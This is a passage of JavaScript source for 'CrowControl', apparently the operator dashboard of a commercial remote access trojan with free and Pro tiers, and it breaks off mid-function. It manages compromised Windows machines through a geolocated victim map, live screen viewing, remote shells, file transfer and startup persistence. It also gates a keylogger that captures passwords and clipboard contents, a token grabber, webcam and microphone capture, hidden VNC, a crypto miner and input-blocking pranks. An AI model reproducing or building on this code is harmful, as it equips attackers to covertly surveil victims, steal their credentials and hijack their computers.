/**
 * CrowControl — Dashboard App Logic (Sidebar Layout)
 *
 * Viewer layout:  Screen (left, flex:1)  |  Tools sidebar (right, 320px)
 * Sidebar tools:  Terminal · File Explorer · Device Control  — accordion sections
 * Terminal:       Multi-session CMD / PowerShell with tabs + history
 * Files:          Browse, download (WebSocket b64), upload
 * Fullscreen:     Hides sidebar + topbar via CSS class
 */

const App = (() => {
  const WS_URL = `${location.protocol === 'https:' ? 'wss:' : 'ws:'}//${location.host}`;
  const RECONNECT_DELAY_MS = 2500;

  // ── State ───────────────────────────────────────────────────────────────────
  let ws             = null;
  let devices        = {};
  let activeDeviceId = null;
  let inputEnabled   = false;
  let isFullscreen   = false;
  let thumbnailCanvases = {};
  let fpsCounters       = {};
  let confirmCallback   = null;

  // Terminal
  const sessions = {};        // sessionId → { id, shell, label, lines:[], history:[], histIdx }
  let activeSessionId = null;
  let termNewMenuOpen = false;

  // File explorer
  let fsCurrentPath = 'drives';
  let fsParentPath  = null;

  // Section open state
  const sectionOpen = { terminal: true, files: false, power: false };

  // ── DOM ─────────────────────────────────────────────────────────────────────
  const $statusDot    = document.getElementById('status-dot');
  const $statusLabel  = document.getElementById('status-label');
  const $countBadge   = document.getElementById('device-count-badge');
  const $deviceGrid   = document.getElementById('device-grid');
  const $emptyState   = document.getElementById('empty-state');
  const $tbody        = document.getElementById('devices-tbody');

  const $viewerOverlay = document.getElementById('viewer-overlay');
  const $viewerHostname= document.getElementById('viewer-hostname');
  const $viewerRes     = document.getElementById('viewer-resolution');
  const $viewerFps     = document.getElementById('viewer-fps');
  const $screenCanvas  = document.getElementById('screen-canvas');
  const $cursorOverlay = document.getElementById('cursor-overlay');
  const $btnToggleInput= document.getElementById('btn-toggle-input');
  const $btnInputLabel = document.getElementById('btn-input-label');
  const $btnFullscreen = document.getElementById('btn-fullscreen');
  const $fsIconExpand  = document.getElementById('fs-icon-expand');
  const $fsIconShrink  = document.getElementById('fs-icon-shrink');
const $btnFullscreenLabel = document.getElementById('btn-fullscreen-label');
  const $screenCtx     = $screenCanvas.getContext('2d');

  // Sidebar
  const $viewerSidebar = document.getElementById('viewer-sidebar');
  const $btnStartup    = document.getElementById('btn-startup');
  const $btnStartupLbl = document.getElementById('btn-startup-label');

  // Terminal DOM
  const $termTabs     = document.getElementById('term-tabs');
  const $termEmpty    = document.getElementById('term-empty');
  const $termOutput   = document.getElementById('terminal-output');
  const $termInput    = document.getElementById('terminal-input');
  const $termInputRow = document.getElementById('terminal-input-row');
  const $termPrompt   = document.getElementById('terminal-prompt');
  const $termNewMenu  = document.getElementById('term-new-menu');

  // Files DOM
  const $filesList      = document.getElementById('files-list');
  const $filesBreadcrumb= document.getElementById('files-breadcrumb');
  const $filesUpBtn     = document.getElementById('files-up-btn');
  const $filesSpinner   = document.getElementById('files-spinner');
  const $uploadInput    = document.getElementById('upload-input');

  // Keylogger DOM
  const $btnKeyloggerStart  = document.getElementById('btn-keylogger-start');
  const $btnKeyloggerStop   = document.getElementById('btn-keylogger-stop');
  const $klStatusDot        = document.getElementById('kl-status-dot');
  const $klStatusText       = document.getElementById('kl-status-text');
  const $klEntryCount       = document.getElementById('kl-entry-count');
  const $klSearch           = document.getElementById('kl-search');
  const $klPanelKeys        = document.getElementById('kl-panel-keys');
  const $klPanelClipboard   = document.getElementById('kl-panel-clipboard');
  const $klPanelPasswords   = document.getElementById('kl-panel-passwords');
  const $klTabKeys          = document.getElementById('kl-tab-keys');
  const $klTabClip          = document.getElementById('kl-tab-clip');
  const $klTabPass          = document.getElementById('kl-tab-pass');

  // Keylogger state
  let klEntries    = [];  // { window, text, is_password, ts }
  let klTab        = 'keys';

  // Confirm
  const $confirmOverlay = document.getElementById('confirm-overlay');
  const $confirmTitle   = document.getElementById('confirm-title');
  const $confirmMessage = document.getElementById('confirm-message');
  const $confirmOk      = document.getElementById('confirm-ok');

  // ── WebSocket ────────────────────────────────────────────────────────────────
  function connect() {
    // Static UI preview ? no live connection.
    setStatus('offline');
    return;
    setStatus('connecting');
    ws = new WebSocket(WS_URL);

    ws.onopen = () => {
      setStatus('online');
      _subscribedDevices.clear();
      _lastDeviceListSig = '';
      const token = localStorage.getItem('cc_auth_token') || '';
      ws.send(JSON.stringify({ type: 'register_browser', token }));
    };

    ws.onmessage = (ev) => {
      let msg;
      try { msg = JSON.parse(ev.data); } catch { return; }
      try {
        switch (msg.type) {
          case 'device_list':     return handleDeviceList(msg.devices);
          case 'frame':           return handleFrame(msg);
          case 'terminal_output': return handleTerminalOutput(msg);
          case 'startup_status':  return handleStartupStatus(msg);
          case 'fs_entries':      return handleFsEntries(msg);
          case 'fs_file_data':    return handleFsFileData(msg);
          case 'fs_upload_start_ack': return handleFsUploadStartAck(msg);
          case 'fs_upload_ok':    return handleFsUploadOk(msg);
          case 'fs_delete_ok':    return handleFsDeleteOk(msg);
          case 'fs_rename_ok':    return handleFsRenameOk(msg);
          case 'ps_list_data':    return handlePsListData(msg);
          case 'ps_kill_result':  return handlePsKillResult(msg);
          case 'sys_info_data':   return handleSysInfoData(msg);
          case 'webcam_frame':    return handleWebcamFrame(msg);
          case 'webcam_error':    return handleWebcamError(msg);
          case 'mic_chunk':       return handleMicChunk(msg);
          case 'mic_error':       return handleMicError(msg);
          case 'sysaudio_started': return handleSysaudioStarted(msg);
          case 'sysaudio_chunk':  return handleSysaudioChunk(msg);
          case 'sysaudio_error':  return handleSysaudioError(msg);
          case 'chat_message':    return handleChatMessage(msg);
          case 'chat_close':      return handleChatClose(msg);
          case 'grabbed_tokens':  return handleGrabbedTokens(msg);
          case 'keylogger_data':  return handleKeyloggerData(msg);
          case 'rdp_frame':             return handleRdpFrame(msg);
          case 'hvnc_frame':            return handleHvncFrame(msg);
          case 'hvnc_status':           return handleHvncStatus(msg);
          case 'monitor_switched':      return handleMonitorSwitched(msg);
          case 'monitors_info':         return handleMonitorsInfo(msg);
          case 'miner_list':            return handleMinerList(msg);
          case 'miner_status':          return handleMinerStatus(msg);
          case 'build_log':             return handleBuildLog(msg);
          case 'blocked_apps_status':   return handleBlockedAppsStatus(msg);
          case 'agent_build_log':       return handleAgentBuildLog(msg);
          // -- Auth / Plan
          case 'auth_required':   localStorage.removeItem('cc_auth_token'); window.location.href='/login'; return;
          case 'user_info':       return handleUserInfo(msg);
          case 'pro_required':    return showProRequired(msg.command);
          // -- Support chat
          case 'chat_opened':     return handleChatOpened(msg);
          case 'ws_chat_incoming':return handleChatIncoming(msg);
          case 'chat_closed':     return handleSupportChatClosed(msg);
          case 'new_announcement':return handleNewAnnouncement(msg.announcement);
          case 'set_wallpaper_result': return handleSetWallpaperResult(msg);
          case 'jumpscare_result': return handleJumpscareResult(msg);
          case 'screen_fx_result': return handleScreenFxResult(msg);
          case 'volume_result': return handleVolumeResult(msg);
          case 'input_block_result': return handleInputBlockResult(msg);
          case 'tts_result': return handleTtsResult(msg);
          case 'bug_reply':       return handleBugReply(msg.bug);
          case 'bug_closed':      return handleBugClosed(msg.bugId);
        }
      } catch(e) {
        console.error('[ERR] onmessage handler crashed for type=' + (msg && msg.type), e);
      }
    };

    ws.onclose = () => { setStatus('offline'); ws = null; try { Object.keys(_fsUploadWaiters).forEach(k => { if (_fsUploadWaiters[k]) _fsUploadWaiters[k]({ error: 'Connection to server lost' }); }); } catch(e) {} try { if (sysAudioActive) stopAudioListen(true); } catch(e) {} setTimeout(connect, RECONNECT_DELAY_MS); };
    ws.onerror = () => ws.close();
  }

  function send(obj) {
    if (ws && ws.readyState === WebSocket.OPEN) {
      ws.send(JSON.stringify(obj));
    }
  }

  // ── Status ──────────────────────────────────────────────────────────────────
  function setStatus(state) {
    $statusDot.className   = 'status-dot ' + state;
    $statusLabel.textContent = { online:'Connected', connecting:'Connecting…', offline:'Preview mode' }[state];
  }

  // ── Device list & World Map ──────────────────────────────────────────────────
  let _subscribedDevices = new Set();
  let _lastDeviceListSig = '';

  function handleDeviceList(list) {
    devices = {};
    if (!Array.isArray(list)) return;
    list.forEach(d => { devices[d.id] = d; });
    // Skip expensive re-render if nothing meaningful changed (server broadcasts every 30s)
    const sig = list.map(d => [
      d.id, d.hostname || '', d.isOnline ? 1 : 0, d.status || '', d.locked ? 1 : 0, d.startup ? 1 : 0,
      d.os || '', d.resolution ? (d.resolution.w + 'x' + d.resolution.h) : '', d.country_code || '',
      d.monitor_count || 1, d.ip || ''
    ].join('|')).join(',');
    const changed = sig !== _lastDeviceListSig;
    _lastDeviceListSig = sig;
    if (changed) {
      renderGrid();
      renderTable();
      renderWorldMap();
    }
    if ($countBadge) $countBadge.textContent = `${list.length} device${list.length !== 1 ? 's' : ''}`;
    if ($emptyState) $emptyState.style.display = list.length === 0 ? 'flex' : 'none';
    // Subscribe only to devices we're not already subscribed to; thumbnails use low-FPS background mode
    list.forEach(d => {
      if (!_subscribedDevices.has(d.id)) {
        _subscribedDevices.add(d.id);
        send({ type: 'subscribe', deviceId: d.id, background: d.id !== activeDeviceId });
      }
    });
    // Keep active viewer at full FPS
    if (activeDeviceId && devices[activeDeviceId]) {
      send({ type: 'subscribe', deviceId: activeDeviceId, background: false });
      updateStartupToggle(devices[activeDeviceId].startup);
    }
    if (changed) scheduleStatsReload();
  }

  // ── Interactive Leaflet Dark Map & GeoIP Breakdown ─────────────────────────
  let _leafletMap = null;
  let _leafletMarkerGroup = null;

  const COUNTRY_NAMES = {
    'US': { name: 'United States', flag: '🇺🇸', lat: 38.0, lng: -97.0 },
    'DE': { name: 'Germany', flag: '🇩🇪', lat: 51.16, lng: 10.45 },
    'GB': { name: 'United Kingdom', flag: '🇬🇧', lat: 55.37, lng: -3.43 },
    'CA': { name: 'Canada', flag: '🇨🇦', lat: 56.13, lng: -106.34 },
    'FR': { name: 'France', flag: '🇫🇷', lat: 46.22, lng: 2.21 },
    'NL': { name: 'Netherlands', flag: '🇳🇱', lat: 52.13, lng: 5.29 },
    'RU': { name: 'Russia', flag: '🇷🇺', lat: 61.52, lng: 105.31 },
    'BR': { name: 'Brazil', flag: '🇧🇷', lat: -14.23, lng: -51.92 },
    'AU': { name: 'Australia', flag: '🇦🇺', lat: -25.27, lng: 133.77 },
    'JP': { name: 'Japan', flag: '🇯🇵', lat: 36.20, lng: 138.25 },
    'PL': { name: 'Poland', flag: '🇵🇱', lat: 51.91, lng: 19.14 },
    'UA': { name: 'Ukraine', flag: '🇺🇦', lat: 48.37, lng: 31.16 },
    'CZ': { name: 'Czech Republic', flag: '🇨🇿', lat: 49.81, lng: 15.47 },
    'SK': { name: 'Slovakia', flag: '🇸🇰', lat: 48.66, lng: 19.69 },
    'RO': { name: 'Romania', flag: '🇷🇴', lat: 45.94, lng: 24.96 },
    'IT': { name: 'Italy', flag: '🇮🇹', lat: 41.87, lng: 12.56 },
    'ES': { name: 'Spain', flag: '🇪🇸', lat: 40.46, lng: -3.74 },
    'IN': { name: 'India', flag: '🇮🇳', lat: 20.59, lng: 78.96 },
    'AT': { name: 'Austria', flag: '🇦🇹', lat: 47.51, lng: 14.55 },
    'CH': { name: 'Switzerland', flag: '🇨🇭', lat: 46.81, lng: 8.22 },
    'SE': { name: 'Sweden', flag: '🇸🇪', lat: 60.12, lng: 18.64 },
    'NO': { name: 'Norway', flag: '🇳🇴', lat: 60.47, lng: 8.46 },
    'FI': { name: 'Finland', flag: '🇫🇮', lat: 61.92, lng: 25.74 },
    'DK': { name: 'Denmark', flag: '🇩🇰', lat: 56.26, lng: 9.50 },
    'BE': { name: 'Belgium', flag: '🇧🇪', lat: 50.50, lng: 4.46 },
    'HU': { name: 'Hungary', flag: '🇭🇺', lat: 47.16, lng: 19.50 },
    'PT': { name: 'Portugal', flag: '🇵🇹', lat: 39.39, lng: -8.22 },
    'TR': { name: 'Turkey', flag: '🇹🇷', lat: 38.96, lng: 35.24 },
    'CN': { name: 'China', flag: '🇨🇳', lat: 35.86, lng: 104.19 },
    'MX': { name: 'Mexico', flag: '🇲🇽', lat: 23.63, lng: -102.55 },
    'AR': { name: 'Argentina', flag: '🇦🇷', lat: -38.41, lng: -63.61 },
  };

  const COUNTRY_KEYS = Object.keys(COUNTRY_NAMES);

  function getFlagEmoji(cc) {
    if (!cc || typeof cc !== 'string' || cc.length !== 2) return '🌐';
    try {
      const codePoints = cc.toUpperCase().split('').map(c => 127397 + c.charCodeAt(0));
      return String.fromCodePoint(...codePoints);
    } catch(e) {
      return '🌐';
    }
  }

  function getDeviceCountry(dev) {
    const candidateCc = (dev.country_code && dev.country_code !== 'N/A' && typeof dev.country_code === 'string') ? dev.country_code.trim().toUpperCase() : '';
    const rawCc = /^[A-Z]{2}$/.test(candidateCc) ? candidateCc : null;
    const info = (rawCc && COUNTRY_NAMES[rawCc]) ? COUNTRY_NAMES[rawCc] : null;

    const countryName = (dev.country && dev.country !== 'N/A' && typeof dev.country === 'string') ? dev.country : (info ? info.name : 'Unknown Location');
    const flag = info ? info.flag : (rawCc ? getFlagEmoji(rawCc) : '🌐');

    let lat = 0;
    let lng = 0;
    if (typeof dev.lat === 'number' && dev.lat !== 0) {
      lat = dev.lat;
      lng = typeof dev.lng === 'number' ? dev.lng : 0;
    } else if (info) {
      lat = info.lat;
      lng = info.lng;
    } else {
      lat = 25.0;
      lng = 10.0;
    }

    return {
      code: rawCc || 'UNKNOWN',
      name: countryName,
      city: (dev.city && dev.city !== 'N/A' && typeof dev.city === 'string') ? dev.city : '',
      ip: (dev.ip && dev.ip !== 'N/A') ? String(dev.ip) : '',
      flag: typeof flag === 'string' ? flag : '🌐',
      lat,
      lng,
    };
  }

  function initRealWorldMap() {
    const mapEl = document.getElementById('real-world-map');
    if (!mapEl || typeof L === 'undefined' || _leafletMap) return;

    try {
      _leafletMap = L.map('real-world-map', {
        center: [25, 10],
        zoom: 2,
        minZoom: 1,
        maxZoom: 14,
        zoomControl: false,
        attributionControl: false,
      });

      L.control.zoom({ position: 'bottomright' }).addTo(_leafletMap);

      // Clean, dark canvas map with NO API key requirement
      L.tileLayer('https://server.arcgisonline.com/ArcGIS/rest/services/Canvas/World_Dark_Gray_Base/MapServer/tile/{z}/{y}/{x}', {
        maxZoom: 16,
        subdomains: ['server', 'services'],
      }).addTo(_leafletMap);

      _leafletMarkerGroup = L.layerGroup().addTo(_leafletMap);
    } catch(e) {
      console.error('[Leaflet Map Init Error]', e);
    }
  }

  function renderWorldMap() {
    const list = Object.values(devices);
    const onlineCount = list.filter(d => d.status === 'online').length;
    const totalCount  = list.length;

    // Update stats
    const hubOn = document.getElementById('hub-online-count');
    const hubTot = document.getElementById('hub-total-count');
    const metOn = document.getElementById('metric-online');
    const metTot = document.getElementById('metric-total');
    if (hubOn) hubOn.textContent = onlineCount;
    if (hubTot) hubTot.textContent = totalCount;
    if (metOn) metOn.textContent = onlineCount;
    if (metTot) metTot.textContent = totalCount;

    // Update Quota Bar
    const isPro = _ccUser && _ccUser.plan === 'pro';
    const quotaVal = document.getElementById('quota-val');
    const quotaFill = document.getElementById('quota-bar-fill');
    const quotaDesc = document.getElementById('quota-desc');
    if (quotaVal) {
      quotaVal.textContent = isPro ? `${totalCount} (Unlimited Pro)` : `${totalCount} / 5 Used`;
    }
    if (quotaFill) {
      const pct = isPro ? 100 : Math.min(100, Math.round((totalCount / 5) * 100));
      quotaFill.style.width = pct + '%';
      quotaFill.style.background = isPro ? 'linear-gradient(90deg,#22c55e,#3b82f6)' : pct >= 100 ? '#ef4444' : 'linear-gradient(90deg,#3b82f6,#e60000)';
    }
    if (quotaDesc) {
      quotaDesc.textContent = isPro ? 'Pro plan active: Unlimited simultaneous device connections.' : 'Free tier limit: 5 devices max. Additional devices require Pro.';
    }

    if (!_leafletMap) {
      initRealWorldMap();
    }

    // Update Leaflet Markers & Country Breakdown
    const countryCounts = {};
    if (_leafletMarkerGroup) {
      _leafletMarkerGroup.clearLayers();

      list.forEach(dev => {
        const isOnline = dev.status === 'online';
        const geo = getDeviceCountry(dev);
        countryCounts[geo.code] = (countryCounts[geo.code] || 0) + 1;

        const iconHtml = `
          <div style="position:relative;width:24px;height:24px;display:flex;align-items:center;justify-content:center">
            <div style="position:absolute;inset:0;border-radius:50%;background:${isOnline ? 'rgba(34,197,94,0.35)' : 'rgba(100,116,139,0.2)'};animation:${isOnline ? 'ping-wave 2s infinite' : 'none'}"></div>
            <div style="width:10px;height:10px;border-radius:50%;background:${isOnline ? '#22c55e' : '#64748b'};border:2px solid #ffffff;box-shadow:0 0 10px ${isOnline ? '#22c55e' : '#000'}"></div>
          </div>
        `;

        const customIcon = L.divIcon({
          html: iconHtml,
          className: 'custom-leaflet-marker',
          iconSize: [24, 24],
          iconAnchor: [12, 12],
        });

        const marker = L.marker([geo.lat, geo.lng], { icon: customIcon });
        marker.bindPopup(`
          <div style="background:#0f1117;color:#e8eaf0;padding:6px 8px;font-family:sans-serif;font-size:12px;min-width:160px;border-radius:6px;">
            <div style="font-weight:700;color:#fff;margin-bottom:3px;display:flex;align-items:center;gap:6px">
              <span style="font-size:15px">${escHtml(geo.flag)}</span>
              <span style="font-size:13px">${escHtml(dev.hostname || 'Device')}</span>
            </div>
            <div style="color:#94a3b8;font-size:11px;margin-bottom:3px">${escHtml(geo.city ? geo.city + ', ' : '')}${escHtml(geo.name)}</div>
            <div style="color:#818cf8;font-size:10.5px;font-family:var(--mono);margin-bottom:6px">IP: ${escHtml(geo.ip || dev.ip || 'N/A')} &bull; ${escHtml(dev.os || 'Windows')}</div>
            <div style="display:flex;align-items:center;justify-content:space-between;padding-top:4px;border-top:1px solid rgba(255,255,255,0.08)">
              <span style="font-size:10px;color:${isOnline ? '#22c55e' : '#94a3b8'};font-weight:700">${isOnline ? '● ONLINE' : '○ OFFLINE'}</span>
              <button onclick="App.openViewer('${escHtml(dev.id)}')" style="background:#f43f5e;color:#fff;border:none;padding:3px 10px;border-radius:4px;font-size:11px;font-weight:600;cursor:pointer">Connect</button>
            </div>
          </div>
        `);
        _leafletMarkerGroup.addLayer(marker);
      });

      if (list.length > 0 && _leafletMap) {
        _leafletMap.invalidateSize();
      }
    }

    // Update Country Breakdown list on side
    const cList = document.getElementById('hub-countries-list');
    if (cList) {
      const sorted = Object.entries(countryCounts).sort((a, b) => b[1] - a[1]);
      if (!sorted.length) {
        cList.innerHTML = '<div style="color:var(--text-3);font-size:11.5px">No active connections</div>';
      } else {
        cList.innerHTML = sorted.map(([code, count]) => {
          const safeCode = escHtml(code);
          const info = COUNTRY_NAMES[code] || { name: safeCode, flag: '🌐' };
          return `
            <div style="display:flex;align-items:center;justify-content:space-between;color:var(--text-1);font-size:11.5px">
              <span style="display:flex;align-items:center;gap:6px">
                <span style="font-size:13px">${escHtml(info.flag || '🌐')}</span>
                <span style="overflow:hidden;text-overflow:ellipsis;white-space:nowrap;max-width:130px">${escHtml(info.name || safeCode)}</span>
              </span>
              <span style="font-family:var(--mono);font-weight:700;color:var(--accent-2)">${count}</span>
            </div>
          `;
        }).join('');
      }
    }
  }

  // -- Device grid --
  function renderGrid() {
    if (!$deviceGrid) return;
    Array.from($deviceGrid.children).forEach(el => {
      if (!devices[el.dataset.deviceId]) el.remove();
    });
    Object.values(devices).forEach(device => {
      try {
        if (document.querySelector(`[data-device-id="${device.id}"]`)) {
          updateCard(device); return;
        }
        const card = createCard(device);
        $deviceGrid.appendChild(card);
        const c = card.querySelector('canvas');
        if (c) thumbnailCanvases[device.id] = { canvas: c, ctx: c.getContext('2d') };
      } catch(e) {
        console.error('[ERR] renderGrid createCard failed for device', device.id, e);
      }
    });
  }

  function deleteDevice(deviceId, e) {
    if (e && e.stopPropagation) e.stopPropagation();
    const dev = devices[deviceId];
    const name = dev ? dev.hostname : 'this device';
    if (!confirm(`Delete "${name}"?\n\nIf the device is online or starts again, it will be removed from your workspace and the connector will be uninstalled.`)) {
      return;
    }
    send({ type: 'delete_device', deviceId });
    delete devices[deviceId];
    delete thumbnailCanvases[deviceId];
    renderGrid();
    renderTable();
    if (activeDeviceId === deviceId) {
      closeViewer();
    }
  }

  function createCard(device) {
    const div = document.createElement('div');
    const isOnline = device.status === 'online';
    div.className = 'device-card' + (device.locked ? ' locked' : '') + (!isOnline ? ' offline' : '');
    div.dataset.deviceId = device.id;
    div.id = `card-${device.id}`;
    const res = device.resolution || {};
    const parsedW = parseInt(res.w, 10);
    const parsedH = parseInt(res.h, 10);
    const w = (!isNaN(parsedW) && parsedW > 0 && parsedW <= 10000) ? parsedW : 1920;
    const h = (!isNaN(parsedH) && parsedH > 0 && parsedH <= 10000) ? parsedH : 1080;
    const flag = getFlagEmoji(device.country_code);
    div.innerHTML = `
      <div class="card-screen">
        <canvas width="${w}" height="${h}"></canvas>
        <button class="card-delete-btn" onclick="App.deleteDevice('${escHtml(device.id)}', event)" title="Delete & remove device">🗑️</button>
        <div class="card-screen-placeholder" id="placeholder-${escHtml(device.id)}">
          <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.5">
            <rect x="2" y="3" width="20" height="14" rx="2"/>
            <path d="M8 21h8M12 17v4"/>
          </svg>
          <span>${isOnline ? 'Waiting for stream…' : 'Device Offline'}</span>
        </div>
        ${isOnline ? `<div class="card-live-badge" id="live-badge-${escHtml(device.id)}" style="display:none">LIVE</div>` : `<div class="card-live-badge" style="background:rgba(255,255,255,0.1);color:var(--text-3);border-color:rgba(255,255,255,0.1)">OFFLINE</div>`}
        <div class="card-view-overlay">
          <div class="card-view-pill">
            ${device.locked ? '🔒 Upgrade to Manage (5 Free Limit)' : `<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"/><circle cx="12" cy="12" r="3"/></svg> Manage Device`}
          </div>
        </div>
      </div>
      <div class="card-info">
        <div style="display:flex;align-items:center;justify-content:space-between;gap:6px;">
          <span class="card-hostname"><span style="margin-right:4px;">${flag}</span>${escHtml(device.hostname)}</span>
          ${device.locked ? `<span class="plan-tag pro" style="font-size:8.5px;padding:1px 5px;">5 LIMIT</span>` : ''}
        </div>
        <div class="card-meta">
          <span class="card-tag" title="${escHtml(device.os || '')}">${escHtml(device.os || 'Windows')}</span>
          <span class="card-fps-tag" id="fps-tag-${escHtml(device.id)}">${isOnline ? (device.fps || '--') + ' fps' : 'offline'}</span>
        </div>
      </div>
    `;
    div.addEventListener('click', () => {
      if (device.locked) {
        showProRequired('device_limit');
      } else {
        openViewer(device.id);
      }
    });
    div.addEventListener('keydown', e => {
      if (e.key === 'Enter') {
        if (device.locked) showProRequired('device_limit');
        else openViewer(device.id);
      }
    });
    div.setAttribute('role', 'button');
    div.setAttribute('tabindex', '0');
    return div;
  }

  function updateCard(device) {
    const el = document.getElementById(`fps-tag-${device.id}`);
    const isOnline = device.status === 'online';
    if (el) el.textContent = isOnline ? `${device.fps || '--'} fps` : 'offline';
  }

  // -- Table --
  function renderTable() {
    if (!$tbody) return;
    $tbody.innerHTML = '';
    Object.values(devices).forEach(device => {
      try {
        const tr = document.createElement('tr');
        const age = Math.round((Date.now() - (device.connectedAt || Date.now())) / 1000);
        const res = device.resolution || {};
        const resW = parseInt(res.w, 10) || 1920;
        const resH = parseInt(res.h, 10) || 1080;
        const isOnline = device.status === 'online';
        const flag = getFlagEmoji(device.country_code);
        tr.innerHTML = `
          <td><span style="margin-right:5px;">${flag}</span><strong>${escHtml(device.hostname)}</strong> ${device.locked ? `<span class="plan-tag pro" style="font-size:8px;padding:1px 4px;margin-left:4px;">5 LIMIT</span>` : ''}</td>
          <td>${escHtml(device.os || 'Windows')}</td>
          <td class="mono">${resW}x${resH}</td>
          <td class="mono" id="table-fps-${device.id}">${isOnline ? (device.fps || '--') + ' fps' : '-'}</td>
          <td>${formatAge(age)}</td>
          <td>${device.startup ? '<span class="status-badge online">● Enabled</span>' : '<span class="status-badge offline">○ Disabled</span>'}</td>
          <td>${isOnline ? '<span class="status-badge online">● Online</span>' : '<span class="status-badge offline">○ Offline</span>'}</td>
          <td class="device-action-cell">
            ${device.locked
              ? `<button class="btn-view" onclick="App.showProRequired('device_limit')" style="background:rgba(230,57,70,0.15);color:#ff5c6a;border-color:rgba(230,57,70,0.3);">🔒 Limit</button>`
              : `<button class="btn-view" onclick="App.openViewer('${escHtml(device.id)}')">${isOnline ? 'Manage' : 'View'}</button>`
            }
            <button class="btn-view btn-offline-view" type="button" onclick="App.openOfflineBrowser('${escHtml(device.id)}')" title="Offline Browser (PRO)">Offline<span class="plan-tag pro">PRO</span></button>
            <button class="btn-delete-device" onclick="App.deleteDevice('${escHtml(device.id)}', event)" title="Delete & remove device">🗑️</button>
          </td>
        `;
        $tbody.appendChild(tr);
      } catch(e) {
        console.error('[ERR] renderTable row failed', device.id, e);
      }
    });
  }

  // ── Frame handling ───────────────────────────────────────────────────────────
  // -- Frame rendering: pending frames per canvas (latest wins, stale dropped) --
  const _pendingFrames = new Map(); // deviceId -> { ctx, bitmap, canvas }

  function handleFrame(msg) {
    if (document.hidden) return;
    const { deviceId, data, w, h } = msg;
    const viewerOpen = $viewerOverlay && $viewerOverlay.classList.contains('active');
    if (thumbnailCanvases[deviceId]) {
      const tc = thumbnailCanvases[deviceId];
      if (!viewerOpen && tc.canvas && tc.canvas.offsetParent !== null) {
        paintFrame(tc.ctx, data, w, h, tc.canvas, deviceId);
        const ph = document.getElementById(`placeholder-${deviceId}`);
        const lb = document.getElementById(`live-badge-${deviceId}`);
        if (ph) ph.style.display = 'none';
        if (lb) lb.style.display = '';
      }
    }
    if (activeDeviceId === deviceId) {
      paintFrame($screenCtx, data, w, h, $screenCanvas, deviceId + '_main');
      updateFpsCounter(deviceId);
    }
  }

  function paintFrame(ctx, b64, w, h, canvas, frameKey) {
    // Use createImageBitmap if available — much faster than new Image()
    if (typeof createImageBitmap === 'function') {
      // Convert base64 to Blob without creating an intermediate URL
      try {
        const bin = atob(b64);
        const arr = new Uint8Array(bin.length);
        for (let i = 0; i < bin.length; i++) arr[i] = bin.charCodeAt(i);
        const blob = new Blob([arr], { type: 'image/jpeg' });
        // Cancel any pending frame for this key — only render the latest
        if (_pendingFrames.has(frameKey)) {
          _pendingFrames.get(frameKey)._cancelled = true;
        }
        const token = { _cancelled: false };
        _pendingFrames.set(frameKey, token);
        createImageBitmap(blob).then(bitmap => {
          if (token._cancelled) { bitmap.close(); return; }
          _pendingFrames.delete(frameKey);
          requestAnimationFrame(() => {
            if (canvas.width !== w || canvas.height !== h) {
              canvas.width = w; canvas.height = h;
            }
            ctx.drawImage(bitmap, 0, 0);
            bitmap.close();
          });
        }).catch(() => {});
      } catch(e) { /* fallback below */ }
    } else {
      // Fallback: classic Image() approach
      if (canvas.width !== w || canvas.height !== h) { canvas.width = w; canvas.height = h; }
      const img = new Image();
      img.onload = () => ctx.drawImage(img, 0, 0);
      img.src = 'data:image/jpeg;base64,' + b64;
    }
  }

  function updateFpsCounter(deviceId) {
    if (!fpsCounters[deviceId]) fpsCounters[deviceId] = { frames: 0, last: Date.now() };
    const c = fpsCounters[deviceId];
    c.frames++;
    const now = Date.now();
    if (now - c.last >= 1000) {
      const fps = c.frames; c.frames = 0; c.last = now;
      $viewerFps.textContent = `${fps} fps`;
      const te = document.getElementById(`table-fps-${deviceId}`);
      if (te) te.textContent = `${fps} fps`;
      const ge = document.getElementById(`fps-tag-${deviceId}`);
      if (ge) ge.textContent = `${fps} fps`;
    }
  }

  // ── Startup ──────────────────────────────────────────────────────────────────
  function handleStartupStatus(msg) {
    if (devices[msg.deviceId]) {
      devices[msg.deviceId].startup = msg.enabled;
      if (activeDeviceId === msg.deviceId) updateStartupToggle(msg.enabled);
      renderTable();
    }
  }

  function updateStartupToggle(enabled) {
    $btnStartup.classList.toggle('active', enabled);
    $btnStartupLbl.textContent = enabled ? 'ON' : 'OFF';
  }

  function toggleStartup() {
    if (!activeDeviceId) return;
    const newState = !devices[activeDeviceId]?.startup;
    send({ type: 'set_startup', deviceId: activeDeviceId, enabled: newState });
    devices[activeDeviceId].startup = newState;
    updateStartupToggle(newState);
  }

  // ══════════════════════════════════════════════════════════════════════════════
  // ── ACCORDION SECTIONS ────────────────────────────────────────────────────────
  // ══════════════════════════════════════════════════════════════════════════════

  function genUUID() {
    if (typeof crypto !== 'undefined' && typeof crypto.randomUUID === 'function') {
      try { return crypto.randomUUID(); } catch(e) {}
    }
    return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function(c) {
      var r = Math.random() * 16 | 0, v = c === 'x' ? r : (r & 0x3 | 0x8);
      return v.toString(16);
    });
  }

  function openToolView(name) {
    var isPro = _ccUser && _ccUser.plan === 'pro' && (!_ccUser.plan_expires_at || _ccUser.plan_expires_at > Date.now());

    if (name === 'miner') {
      if (!isPro) {
        showProRequired('miner');
        return;
      }
    }
    if (name === 'grabber' && !isPro) {
      showProRequired('grab_tokens');
      return;
    }
    if (name === 'keylogger' && !isPro) {
      showProRequired('keylogger_start');
      return;
    }
    if (name === 'rdp' && !isPro) {
      showProRequired('rdp_start');
      return;
    }
    if (name === 'hvnc' && !isPro) {
      showProRequired('hvnc_start');
      return;
    }

    document.getElementById('tools-menu').style.display = 'none';
    const views = document.querySelectorAll('.tool-view');
    views.forEach(v => v.style.display = 'none');
    
    const target = document.getElementById(`tool-view-${name}`);
    if (target) {
      target.style.display = 'flex';
      if (name === 'files' && activeDeviceId) fsNavigateTo(fsCurrentPath);
      // Keylogger auto-starts on the agent — reflect that in the UI
      if (name === 'keylogger') {
        $btnKeyloggerStart.disabled = true;
        $btnKeyloggerStop.disabled = false;
        $klStatusDot.style.background = '#22c55e';
        $klStatusText.textContent = 'Running — recording input (5 min intervals)';
      }
      // Start RDP stream when opening the view
      if (name === 'rdp' && activeDeviceId) startRdp();
